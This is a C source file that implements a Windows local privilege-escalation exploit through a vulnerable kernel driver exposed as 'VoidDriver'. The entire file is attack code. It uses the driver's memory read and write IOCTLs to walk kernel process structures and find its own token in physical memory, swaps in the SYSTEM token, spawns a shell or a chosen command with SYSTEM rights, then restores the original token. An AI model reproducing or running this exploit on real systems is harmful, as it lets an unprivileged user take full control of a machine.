#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define VREAD  0x222008
#define PREAD  0x222000
#define PWRITE 0x222004

#define PID   0x440
#define LINKS 0x448
#define TOKEN 0x4b8

HANDLE dev;

int io(DWORD code, uint64_t addr, uint64_t *val) {
    uint64_t req[2] = { addr, *val };
    DWORD n;
    if (!DeviceIoControl(dev, code, req, 16, req, 16, &n, NULL))
        return 0;
    *val = req[1];
    return 1;
}

uint64_t vread(uint64_t addr) {
    uint64_t val = 0;
    if (!io(VREAD, addr, &val)) {
        printf("vread %llx failed\n", addr);
        exit(1);
    }
    return val;
}

uint64_t find_phys(uint64_t va) {
    MEMORYSTATUSEX mem = { sizeof(mem) };
    GlobalMemoryStatusEx(&mem);

    uint64_t off = va & 0xfff;
    uint64_t want = vread(va) & ~0xfULL;
    uint64_t val;

    for (uint64_t page = mem.ullTotalPhys & ~0xfffULL; page; ) {
        page -= 0x1000;
        if (!io(PREAD, page + off, &val) || (val & ~0xfULL) != want)
            continue;
        if (!io(PREAD, page + off - 8, &val) || val != vread(va - 8))
            continue;
        if (!io(PREAD, page + off - 16, &val) || val != vread(va - 16))
            continue;
        return page + off;
    }
    return 0;
}

int main(int argc, char **argv) {
    dev = CreateFileA("\\\\.\\VoidDriver", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (dev == INVALID_HANDLE_VALUE) {
        printf("can't open the device: %lu\n", GetLastError());
        return 1;
    }

    LPVOID drivers[1];
    DWORD n;
    EnumDeviceDrivers(drivers, sizeof(drivers), &n);
    uint64_t kbase = (uint64_t)drivers[0];

    HMODULE nt = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    uint64_t rva = (uint64_t)GetProcAddress(nt, "PsInitialSystemProcess") - (uint64_t)nt;

    uint64_t sys = vread(kbase + rva);
    uint64_t me = sys;
    while (vread(me + PID) != GetCurrentProcessId())
        me = vread(me + LINKS) - LINKS;

    printf("kernel  %llx\n", kbase);
    printf("system  %llx\n", sys);
    printf("me      %llx\n", me);

    uint64_t pa = find_phys(me + TOKEN);
    if (!pa) {
        puts("token page not found");
        return 1;
    }
    printf("token   %llx -> phys %llx\n", me + TOKEN, pa);

    uint64_t mine = vread(me + TOKEN);
    uint64_t theirs = vread(sys + TOKEN);
    // printf("mine %llx theirs %llx\n", mine, theirs);
    // getchar();

    io(PWRITE, pa, &theirs);
    fflush(stdout);
    system(argc > 1 ? argv[1] : "cmd");
    io(PWRITE, pa, &mine);
    return 0;
}
